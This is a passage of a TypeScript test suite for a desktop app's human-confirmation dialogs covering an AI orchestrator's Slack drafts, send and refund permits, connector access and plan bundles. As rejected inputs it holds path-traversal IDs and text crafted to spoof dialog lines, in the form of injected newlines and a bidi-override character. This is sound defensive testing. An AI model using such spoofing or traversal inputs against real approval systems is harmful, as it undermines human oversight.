		await expect(cancelled.changeConnectorAccess({ connectorId: "conn-1", receivers: "all", channels: {} })).resolves.toEqual({
			status: "cancelled",
		});
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender, a bad connector and invalid receivers or channels before reading anything", async () => {
		const tooMany = Array.from({ length: 51 }, (_, index) => ({ id: `C${String(index).padStart(4, "0")}` }));
		const projects = Object.fromEntries(Array.from({ length: 101 }, (_, index) => [`p${index}`, [{ id: "C0123ABC" }]]));
		const ok = { connectorId: "conn-1", receivers: "all", channels: {} };
		for (const [input, sender, code] of [
			[ok, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ ...ok, connectorId: "../conn-1" }, undefined, "CONNECTOR_ID_INVALID"],
			[{ ...ok, connectorId: "" }, undefined, "CONNECTOR_ID_INVALID"],
			[{ ...ok, connectorId: 7 }, undefined, "CONNECTOR_ID_INVALID"],
			[{ ...ok, receivers: "workers" }, undefined, "INVALID_CONNECTOR_RECEIVERS"],
			[{ connectorId: "conn-1", channels: {} }, undefined, "INVALID_CONNECTOR_RECEIVERS"],
			[{ ...ok, channels: "C0123ABC" }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: "C0123ABC" } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "D0123ABC" }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "general" }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "" }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "C0123ABC" }, { id: " C0123ABC" }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "C0123ABC", name: "a\nAllow in demo: C9" }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "C0123ABC", name: "x".repeat(81) }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: [{ id: "C0123ABC", name: 3 }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { demo: tooMany } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: { "../demo": [{ id: "C0123ABC" }] } }, undefined, "INVALID_CONNECTOR_CHANNELS"],
			[{ ...ok, channels: projects }, undefined, "INVALID_CONNECTOR_CHANNELS"],
		] as const) {
			const { changeConnectorAccess, fetch, dialog } = setup();
			await expect(changeConnectorAccess(input, sender ?? undefined), JSON.stringify(input).slice(0, 120)).resolves.toMatchObject({
				status: "error",
				code,
			});
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's access cannot be read, and returns its refusals", async () => {
		for (const body of [
			{ ...connectorAccessView(), sha256: "nope" },
			{ ...connectorAccessView(), receivers: "workers" },
			{ ...connectorAccessView(), slack: "yes" },
			{ ...connectorAccessView(), blocked: null },
			{ ...connectorAccessView(), channels: { demo: "C0123ABC" } },
			{ ...connectorAccessView(), identity: { teamId: "", userId: "U0001" } },
		]) {
			const unreadable = setup({}, { connectorAccess: () => json(200, body) });
			await expect(unreadable.changeConnectorAccess({ connectorId: "conn-1", receivers: "all", channels: {} })).resolves.toMatchObject({
				code: UNREADABLE,
			});
			expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
		}

		const changedMeanwhile = { error: "conflict", code: "LADO_CONNECTOR_ACCESS_CHANGED", message: "The access changed." };
		const refused = setup({}, { connectorAccessPut: () => json(409, changedMeanwhile) });
		await expect(refused.changeConnectorAccess({ connectorId: "conn-1", receivers: "all", channels: {} })).resolves.toEqual({
			status: "error",
			code: changedMeanwhile.code,
			message: changedMeanwhile.message,
		});

		const other = setup({}, { connectorAccessPut: () => json(200, connectorAccessView({ connectorId: "conn-2" })) });
		await expect(other.changeConnectorAccess({ connectorId: "conn-1", receivers: "all", channels: {} })).resolves.toMatchObject({
			code: UNREADABLE,
		});
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of APP_LOCALES) {
			const { changeConnectorAccess, dialog } = setup({ locale: () => locale });
			await changeConnectorAccess({
				connectorId: "conn-1",
				receivers: "all",
				channels: { demo: [{ id: "C0123ABC", name: "partner" }, { id: "G0456DEF" }] },
			});
			const catalog = trayCatalogs[locale] as Record<string, string>;
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.connectorAccess.title"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.change"]],
			});
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(catalog["lado.presence.connectorAccess.receiversAll"]);
			expect(detail, locale).toContain(filled(catalog, "lado.presence.connectorAccess.channelAdded", { project: "demo", channel: "G0456DEF" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.connectorAccess.channelRemoved", { project: "demo", channel: "#old (C0999XYZ)" }));
			expect(detail, locale).toContain(
				filled(catalog, "lado.presence.connectorAccess.identity", { workspace: "Acme (T0001)", user: "dev (U0001)" }),
			);
			expect(detail, locale).toContain(catalog["lado.presence.connectorAccess.warningSlack"]);
			if (locale !== "en") {
				expect(catalog["lado.presence.connectorAccess.title"], locale).not.toBe(en["lado.presence.connectorAccess.title"]);
			}
		}
	});
});

// LADO fork: sending a Slack draft the orchestrator made (#253).
describe("approving a Slack draft", () => {
	const draftPath = `/api/v1/lado/connectors/slack/drafts/${DRAFT_ID}`;
	const en = trayCatalogs.en as Record<string, string>;

	it("reads the draft again, names where and as whom it goes with the whole text, then signs the draft's hash", async () => {
		const { approveSlackDraft, calls, dialog, window } = setup();
		// The renderer names only the draft and the hash its card showed.
		const result = await approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA, text: "something else", channel: "C0999XYZ" });

		expect(result).toEqual({ status: "approved", draft: slackDraftView({ state: "sending" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Send this Slack message under your name?",
				buttons: ["Cancel", "Send"],
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				[
					"Workspace: Acme (T0001)",
					"Sends as: dev (U0001)",
					"Channel: #partner (C0123ABC)",
					"Reply in thread: 1712345678.000100",
					"Connector: Slack",
				].join("\n"),
				"Hi, the fix is in review.\nIt should ship tomorrow.",
				en["lado.presence.slackDraft.warning"],
			].join("\n\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${draftPath}`],
			["POST", `${BASE}${draftPath}/approve`],
		]);
		expectSigned(calls[1]!, "POST", JSON.stringify({ sha256: DRAFT_SHA }));
	});

	it("names a new message when the draft is not a thread reply", async () => {
		const draft = slackDraftView({ channel: { id: "G0456DEF" } });
		delete (draft as Partial<LadoPresenceSlackDraft>).thread;
		const { approveSlackDraft, dialog } = setup({}, { slackDraft: () => json(200, { draft }) });
		await approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA });
		const about = (dialogOptions(dialog).detail ?? "").split("\n\n")[0]!.split("\n");
		expect(about.slice(2, 4)).toEqual(["Channel: G0456DEF", en["lado.presence.slackDraft.newMessage"]]);
	});

	it("shows the head of a long text with its whole size, and still signs the hash of the whole text", async () => {
		const text = Array.from({ length: 25 }, (_, index) => `line ${index + 1}`).join("\n");
		const { approveSlackDraft, calls, dialog } = setup({}, { slackDraft: () => json(200, { draft: slackDraftView({ text }) }) });
		await expect(approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA })).resolves.toMatchObject({ status: "approved" });
		const shown = (dialogOptions(dialog).detail ?? "").split("\n\n")[1]!.split("\n");
		expect(shown).toHaveLength(21);
		expect(shown.slice(0, 20)).toEqual(text.split("\n").slice(0, 20));
		expect(shown[20]).toBe(filled(en, "lado.presence.slackDraft.truncated", { lines: 25, chars: Array.from(text).length }));
		expect(shown[20]).toContain("the full text is in the chat card");
		expectSigned(calls[1]!, "POST", JSON.stringify({ sha256: DRAFT_SHA }));

		// One long line is cut too, and a line cannot fake the dialog's other lines.
		const long = `${"x".repeat(1500)}`;
		const wide = setup({}, { slackDraft: () => json(200, { draft: slackDraftView({ text: long }) }) });
		await wide.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA });
		expect((dialogOptions(wide.dialog).detail ?? "").split("\n\n")[1]).toBe(
			`${"x".repeat(1200)}…\n${filled(en, "lado.presence.slackDraft.truncated", { lines: 1, chars: 1500 })}`,
		);
		const short = setup({}, { slackDraft: () => json(200, { draft: slackDraftView({ text: "ok\u202e\r\tdone" }) }) });
		await short.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA });
		expect((dialogOptions(short.dialog).detail ?? "").split("\n\n")[1]).toBe("ok    done");
	});

	it("refuses without a dialog or a proof when the draft is not the one the card showed or no longer waits", async () => {
		const changed = setup();
		await expect(changed.approveSlackDraft({ draftId: DRAFT_ID, sha256: "6".repeat(64) })).resolves.toMatchObject({
			status: "error",
			code: "SLACK_DRAFT_CHANGED",
		});
		expect(changed.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(changed.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		for (const state of ["sending", "sent", "failed", "unknown", "declined", "expired"] as const) {
			const done = setup({}, { slackDraft: () => json(200, { draft: slackDraftView({ state }) }) });
			await expect(done.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA }), state).resolves.toMatchObject({
				status: "error",
				code: "SLACK_DRAFT_NOT_PENDING",
				details: { state },
			});
			expect(done.dialog.showMessageBox, state).not.toHaveBeenCalled();
			expect(done.calls.map(({ init }) => init.method), state).toEqual(["GET"]);
		}

		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted window and a bad draft or hash before reading anything", async () => {
		for (const [input, sender, code] of [
			[{ draftId: DRAFT_ID, sha256: DRAFT_SHA }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ draftId: "draft_1", sha256: DRAFT_SHA }, undefined, "SLACK_DRAFT_ID_INVALID"],
			[{ draftId: `../${DRAFT_ID}`, sha256: DRAFT_SHA }, undefined, "SLACK_DRAFT_ID_INVALID"],
			[{ draftId: DRAFT_ID.toUpperCase(), sha256: DRAFT_SHA }, undefined, "SLACK_DRAFT_ID_INVALID"],
			[{ sha256: DRAFT_SHA }, undefined, "SLACK_DRAFT_ID_INVALID"],
			[{ draftId: DRAFT_ID }, undefined, "SLACK_DRAFT_SHA256_INVALID"],
			[{ draftId: DRAFT_ID, sha256: "5".repeat(63) }, undefined, "SLACK_DRAFT_SHA256_INVALID"],
			[{ draftId: DRAFT_ID, sha256: "A".repeat(64) }, undefined, "SLACK_DRAFT_SHA256_INVALID"],
		] as const) {
			const { approveSlackDraft, fetch, dialog } = setup();
			await expect(approveSlackDraft(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's draft cannot be read, and returns its refusals", async () => {
		for (const draft of [
			{ ...slackDraftView(), id: "draft_ffffffffffffffffffffffff" },
			{ ...slackDraftView(), state: "queued" },
			{ ...slackDraftView(), text: 3 },
			{ ...slackDraftView(), identity: { teamId: "T0001" } },
			{ ...slackDraftView(), channel: { name: "partner" } },
			{ ...slackDraftView(), sha256: "nope" },
		]) {
			const unreadable = setup({}, { slackDraft: () => json(200, { draft }) });
			await expect(unreadable.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA })).resolves.toMatchObject({ code: UNREADABLE });
			expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
		}

		const gone = { error: "not_found", code: "LADO_SLACK_DRAFT_NOT_FOUND", message: "No such draft." };
		const missing = setup({}, { slackDraft: () => json(404, gone) });
		await expect(missing.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA })).resolves.toEqual({
			status: "error",
			code: gone.code,
			message: gone.message,
		});
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();

		const taken = { error: "conflict", code: "LADO_SLACK_DRAFT_NOT_PENDING", message: "The draft is not pending." };
		const refused = setup({}, { slackDraftApprove: () => json(409, taken) });
		await expect(refused.approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA })).resolves.toEqual({
			status: "error",
			code: taken.code,
			message: taken.message,
		});
	});

	it("words the confirmation from main's catalog in every language", async () => {
		const text = Array.from({ length: 22 }, (_, index) => `line ${index + 1}`).join("\n");
		for (const locale of APP_LOCALES) {
			const { approveSlackDraft, dialog } = setup({ locale: () => locale }, { slackDraft: () => json(200, { draft: slackDraftView({ text }) }) });
			await approveSlackDraft({ draftId: DRAFT_ID, sha256: DRAFT_SHA });
			const catalog = trayCatalogs[locale] as Record<string, string>;
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.slackDraft.title"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.slackDraft.confirm"]],
			});
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(filled(catalog, "lado.presence.slackDraft.workspace", { workspace: "Acme (T0001)" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.slackDraft.user", { user: "dev (U0001)" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.slackDraft.channel", { channel: "#partner (C0123ABC)" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.slackDraft.thread", { thread: "1712345678.000100" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.slackDraft.truncated", { lines: 22, chars: Array.from(text).length }));
			expect(detail, locale).toContain(catalog["lado.presence.slackDraft.warning"]);
			if (locale !== "en") {
				expect(catalog["lado.presence.slackDraft.title"], locale).not.toBe(en["lado.presence.slackDraft.title"]);
				expect(catalog["lado.presence.slackDraft.confirm"], locale).not.toBe("");
			}
		}
	});
});

// LADO fork: allowing a send or refund the gate stopped (#282).
describe("approving a send permit", () => {
	const permitPath = `/api/v1/lado/send-permits/${PERMIT_ID}`;
	const en = trayCatalogs.en as Record<string, string>;

	it("reads the permit again and names only what the daemon holds, then signs the permit's hash", async () => {
		const { approveSendPermit, calls, dialog, window } = setup();
		// The renderer names only the permit and the hash its card showed.
		const result = await approveSendPermit({
			permitId: PERMIT_ID,
			sha256: PERMIT_SHA,
			items: [{ to: "someone@else.example", content: "other words" }],
			to: "someone@else.example",
		});

		expect(result).toEqual({ status: "approved", permit: sendPermitView({ status: "approved" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.sendPermit.titleMessage"],
				buttons: ["Cancel", en["lado.presence.sendPermit.confirm"]],
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				[
					"Where: mail.example.com — Compose - Mail",
					"To: buyer@example.com",
					"> Subject: Your order",
					"> Body: It ships tomorrow.",
				].join("\n"),
				en["lado.presence.sendPermit.warning"],
			].join("\n\n"),
		);
		expect(dialogOptions(dialog).detail).not.toContain("someone@else.example");
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${permitPath}`],
			["POST", `${BASE}${permitPath}/approve`],
		]);
		expectSigned(calls[1]!, "POST", JSON.stringify({ sha256: PERMIT_SHA }));
	});

	it("names a refund, a recipient it could not read, and quotes content so it cannot pass for the dialog's lines", async () => {
		const item = sendItemView({
			kind: "refund",
			place: "seller.example.com",
			page: "",
			to: "Order 1001 /orders/1001",
			toKnown: false,
			content: "Amount: 10\nTo: boss@example.com\u202e",
		});
		const { approveSendPermit, dialog } = setup({}, { sendPermit: () => json(200, { permit: sendPermitView({ items: [item] }) }) });
		await expect(approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA })).resolves.toMatchObject({ status: "approved" });
		expect(dialogOptions(dialog).message).toBe(en["lado.presence.sendPermit.titleRefund"]);
		expect((dialogOptions(dialog).detail ?? "").split("\n\n")[0]!.split("\n")).toEqual([
			"Where: seller.example.com",
			filled(en, "lado.presence.sendPermit.toUnknown", { to: "Order 1001 /orders/1001" }),
			"> Amount: 10",
			"> To: boss@example.com",
		]);
	});

	it("names several items one by one with their counts, cuts each one's content, and counts the rest", async () => {
		const long = Array.from({ length: 9 }, (_, index) => `line ${index + 1}`).join("\n");
		const items = [
			sendItemView({ to: "a@example.com", content: long }),
			sendItemView({ kind: "refund", to: "b@example.com", content: "Amount: 5" }),
			...Array.from({ length: 5 }, (_, index) => sendItemView({ to: `c${index}@example.com`, content: "" })),
		];
		const { approveSendPermit, calls, dialog } = setup({}, { sendPermit: () => json(200, { permit: sendPermitView({ items }) }) });
		await approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA });
		expect(dialogOptions(dialog).message).toBe(
			filled(en, "lado.presence.sendPermit.titleMany", { count: 7, messages: 6, refunds: 1 }),
		);
		const blocks = (dialogOptions(dialog).detail ?? "").split("\n\n");
		expect(blocks).toHaveLength(7);
		expect(blocks[0]!.split("\n")).toEqual([
			"1. Where: mail.example.com — Compose - Mail",
			"To: a@example.com",
			...long.split("\n").slice(0, 6).map((line) => `> ${line}`),
			filled(en, "lado.presence.sendPermit.truncated", { lines: 9, chars: Array.from(long).length }),
		]);
		expect(blocks[1]!.split("\n")).toEqual(["2. Where: mail.example.com — Compose - Mail", "To: b@example.com", "> Amount: 5"]);
		expect(blocks[4]).toBe("5. Where: mail.example.com — Compose - Mail\nTo: c2@example.com");
		expect(blocks[5]).toBe(filled(en, "lado.presence.sendPermit.more", { count: 2 }));
		expect(blocks[6]).toBe(en["lado.presence.sendPermit.warning"]);
		expectSigned(calls[1]!, "POST", JSON.stringify({ sha256: PERMIT_SHA }));
	});

	it("refuses without a dialog or a proof when the permit is not the one the card showed or no longer waits", async () => {
		const changed = setup();
		await expect(changed.approveSendPermit({ permitId: PERMIT_ID, sha256: "8".repeat(64) })).resolves.toMatchObject({
			status: "error",
			code: "SEND_PERMIT_CHANGED",
		});
		expect(changed.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(changed.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		for (const status of ["approved", "used"] as const) {
			const done = setup({}, { sendPermit: () => json(200, { permit: sendPermitView({ status }) }) });
			await expect(done.approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA }), status).resolves.toMatchObject({
				status: "error",
				code: "SEND_PERMIT_NOT_WAITING",
				details: { status },
			});
			expect(done.dialog.showMessageBox, status).not.toHaveBeenCalled();
			expect(done.calls.map(({ init }) => init.method), status).toEqual(["GET"]);
		}

		// The developer can still allow what they declined.
		const declined = setup({}, { sendPermit: () => json(200, { permit: sendPermitView({ status: "declined" }) }) });
		await expect(declined.approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA })).resolves.toMatchObject({ status: "approved" });

		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted window and a bad permit or hash before reading anything", async () => {
		for (const [input, sender, code] of [
			[{ permitId: PERMIT_ID, sha256: PERMIT_SHA }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ permitId: `../${PERMIT_ID}`, sha256: PERMIT_SHA }, undefined, "SEND_PERMIT_ID_INVALID"],
			[{ permitId: "permit/1", sha256: PERMIT_SHA }, undefined, "SEND_PERMIT_ID_INVALID"],
			[{ permitId: "", sha256: PERMIT_SHA }, undefined, "SEND_PERMIT_ID_INVALID"],
			[{ sha256: PERMIT_SHA }, undefined, "SEND_PERMIT_ID_INVALID"],
			[{ permitId: PERMIT_ID }, undefined, "SEND_PERMIT_SHA256_INVALID"],
			[{ permitId: PERMIT_ID, sha256: "7".repeat(63) }, undefined, "SEND_PERMIT_SHA256_INVALID"],
			[{ permitId: PERMIT_ID, sha256: "A".repeat(64) }, undefined, "SEND_PERMIT_SHA256_INVALID"],
		] as const) {
			const { approveSendPermit, fetch, dialog } = setup();
			await expect(approveSendPermit(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch, code).not.toHaveBeenCalled();
			expect(dialog.showMessageBox, code).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's permit cannot be read, and returns its refusals", async () => {
		for (const permit of [
			{ ...sendPermitView(), id: "permit-2" },
			{ ...sendPermitView(), status: "queued" },
			{ ...sendPermitView(), source: "chat" },
			{ ...sendPermitView(), sha256: "nope" },
			{ ...sendPermitView(), items: [] },
			{ ...sendPermitView(), items: [{ ...sendItemView(), kind: "payment" }] },
			{ ...sendPermitView(), items: [{ ...sendItemView(), to: 3 }] },
			{ ...sendPermitView(), items: [{ ...sendItemView(), toKnown: "yes" }] },
		]) {
			const unreadable = setup({}, { sendPermit: () => json(200, { permit }) });
			await expect(unreadable.approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA })).resolves.toMatchObject({ code: UNREADABLE });
			expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
		}

		const gone = { error: "not_found", code: "LADO_SEND_PERMIT_NOT_FOUND", message: "No such permit." };
		const missing = setup({}, { sendPermit: () => json(404, gone) });
		await expect(missing.approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA })).resolves.toEqual({
			status: "error",
			code: gone.code,
			message: gone.message,
		});
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();

		const taken = { error: "conflict", code: "LADO_SEND_PERMIT_CHANGED", message: "The permit changed." };
		const refused = setup({}, { sendPermitApprove: () => json(409, taken) });
		await expect(refused.approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA })).resolves.toEqual({
			status: "error",
			code: taken.code,
			message: taken.message,
		});
	});

	it("words the confirmation from main's catalog in every language", async () => {
		const items = [sendItemView({ toKnown: false, to: "Compose /mail/new" }), sendItemView({ kind: "refund" })];
		for (const locale of APP_LOCALES) {
			const { approveSendPermit, dialog } = setup({ locale: () => locale }, { sendPermit: () => json(200, { permit: sendPermitView({ items }) }) });
			await approveSendPermit({ permitId: PERMIT_ID, sha256: PERMIT_SHA });
			const catalog = trayCatalogs[locale] as Record<string, string>;
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: filled(catalog, "lado.presence.sendPermit.titleMany", { count: 2, messages: 1, refunds: 1 }),
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.sendPermit.confirm"]],
			});
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(filled(catalog, "lado.presence.sendPermit.toUnknown", { to: "Compose /mail/new" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.sendPermit.to", { to: "buyer@example.com" }));
			expect(detail, locale).toContain(filled(catalog, "lado.presence.sendPermit.place", { place: "mail.example.com — Compose - Mail" }));
			expect(detail, locale).toContain(catalog["lado.presence.sendPermit.warning"]);
			if (locale !== "en") {
				expect(catalog["lado.presence.sendPermit.titleMessage"], locale).not.toBe(en["lado.presence.sendPermit.titleMessage"]);
				expect(catalog["lado.presence.sendPermit.warning"], locale).not.toBe(en["lado.presence.sendPermit.warning"]);
			}
		}
	});
});

// LADO fork: approving an approval bundle from the chat card (#141).
describe("approveBundle", () => {
	const SHA_2 = "2".repeat(64);
	type BundleResponse = components["schemas"]["LadoApprovalBundleResponse"];

	function bundleResponse(overrides: Partial<BundleResponse> = {}): BundleResponse {
		return {
			id: "lado-bundle-1",
			projectId: "demo",
			orchestratorSessionId: "demo-orchestrator-1",
			state: "proposed",
			supersededCount: 1,
			after: [{ taskId: "lado-task-9", issue: "github:acme/demo#9", title: "Running one", state: "running" }],
			items: [
				{
					position: 0, stage: 1, taskId: "lado-task-1", issue: "github:acme/demo#12", title: "First", taskState: "planned",
					revisionId: "lado-plan-1", revisionNumber: 3, sha256: SHA, risk: "high", parts: 0,
					issueChanged: false, current: true, approvable: true,
				},
				{
					position: 1, stage: 2, taskId: "lado-task-2", issue: "github:acme/demo#13", title: "Second", taskState: "planned",
					revisionId: "lado-plan-2", revisionNumber: 1, sha256: SHA_2, risk: "low", parts: 2,
					issueChanged: true, current: true, approvable: true,
				},
			],
			createdAt: "2026-12-15T00:00:00Z",
			...overrides,
		};
	}

	// The plan of lado-plan-2 belongs to lado-task-2, issue #13.
	function secondPlan(overrides: PlanOverrides = {}): components["schemas"]["LadoPlanResponse"] {
		const plan = planResponse({ title: "Second", ...overrides });
		return {
			...plan,
			revision: { ...plan.revision, id: "lado-plan-2", number: 1, sha256: SHA_2, taskId: "lado-task-2" },
			task: { ...plan.task, id: "lado-task-2", issue: { ...plan.task.issue, number: 13, ref: "github:acme/demo#13", title: "Second" } },
		};
	}

	type BundleRoutes = { bundle?: Route; plan2?: Route; approve?: Route };

	function bundleSetup(routes: BundleRoutes = {}) {
		type Handler = (event: unknown, input?: unknown) => Promise<unknown>;
		const handlers = new Map<string, Handler>();
		const shell = { id: 1 } as unknown as WebContents;
		const calls: { url: string; init: RequestInit }[] = [];
		const fetch = vi.fn(async (url: string, init: RequestInit) => {
			calls.push({ url, init });
			const parsed = new URL(url);
			const { pathname } = parsed;
			if (pathname === "/api/v1/lado/approval-bundles/lado-bundle-1") return routes.bundle ? routes.bundle() : json(200, bundleResponse());
			if (pathname === "/api/v1/lado/plans/lado-plan-1") return json(200, planResponse({ title: "First" }));
			if (pathname === "/api/v1/lado/plans/lado-plan-2") return routes.plan2 ? routes.plan2() : json(200, secondPlan());
			if (pathname === "/api/v1/lado/effective") {
				return json(200, effectiveResponse({ taskId: parsed.searchParams.get("taskId") ?? "" }));
			}
			if (pathname === "/api/v1/lado/approval-bundles/lado-bundle-1/approve") {
				if (routes.approve) return routes.approve();
				return json(200, {
					bundle: bundleResponse({ state: "approved", decidedAt: "2026-12-15T00:01:00Z" }),
					approvals: [{ revisionId: "lado-plan-2", taskId: "lado-task-2", approvalId: "lado-approval-2", waitsFor: ["lado-task-9", "lado-task-1"] }],
				});
			}
			return json(404, { code: "NOT_FOUND", message: pathname });
		});
		const dialog = { showMessageBox: vi.fn(async (..._args: unknown[]) => ({ response: 1, checkboxChecked: false })) };
		registerLadoPresenceIpc({
			ipcMain: { handle: (channel: string, handler: Handler) => handlers.set(channel, handler) } as unknown as LadoPresenceDeps["ipcMain"],
			dialog: dialog as unknown as LadoPresenceDeps["dialog"],
			fetch,
			token: () => "desktop-token",
			daemonBaseUrl: () => BASE,
			parentWindow: () => null,
			locale: () => "en",
			isTrustedSender: (sender) => sender === shell,
			now: () => 1_792_399_940_000,
			randomBytes: (size) => new Uint8Array(size),
		});
		const handler = handlers.get(LADO_PRESENCE_APPROVE_BUNDLE_CHANNEL);
		if (!handler) throw new Error("the bundle channel is not registered");
		return {
			approveBundle: (input: unknown, sender: unknown = shell) => handler({ sender }, input) as Promise<LadoPresenceApproveBundleResult>,
			calls,
			dialog,
			fetch,
		};
	}

	const detail = (dialog: ReturnType<typeof bundleSetup>["dialog"]) => String(dialogOptions(dialog as never).detail);

	it("refuses a caller that is not the app's shell and a malformed choice before reading anything", async () => {
		const { approveBundle, fetch, dialog } = bundleSetup();
		await expect(approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-1", stage: 1 }], dropWaits: [] }, { id: 9 })).resolves.toMatchObject({
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		for (const input of [
			null,
			{ bundleId: "lado-bundle-1", items: [], dropWaits: [] },
			{ bundleId: "../x", items: [{ revisionId: "lado-plan-1", stage: 1 }], dropWaits: [] },
			{ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-1", stage: 0 }], dropWaits: [] },
			{ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-1", stage: 1.5 }], dropWaits: [] },
			{ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-1", stage: 1 }, { revisionId: "lado-plan-1", stage: 2 }], dropWaits: [] },
			{ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-1", stage: 1 }], dropWaits: ["../x"] },
		]) {
			await expect(approveBundle(input)).resolves.toMatchObject({ status: "error", code: "LADO_BUNDLE_INVALID" });
		}
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("refuses an item or a released wait the bundle does not name before the confirmation", async () => {
		const { approveBundle, calls, dialog } = bundleSetup();
		await expect(
			approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-7", stage: 1 }], dropWaits: [] }),
		).resolves.toMatchObject({ code: "LADO_BUNDLE_ITEM_UNKNOWN", details: { revisionId: "lado-plan-7" } });
		await expect(
			approveBundle({ bundleId: "lado-bundle-1", items: [{ revisionId: "lado-plan-2", stage: 2 }], dropWaits: ["lado-task-77"] }),
		).resolves.toMatchObject({ code: "LADO_BUNDLE_WAIT_UNKNOWN", details: { taskId: "lado-task-77" } });
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		// Only the bundle was read; nothing was posted.
		expect(calls.map((call) => new URL(call.url).pathname)).toEqual([
			"/api/v1/lado/approval-bundles/lado-bundle-1",
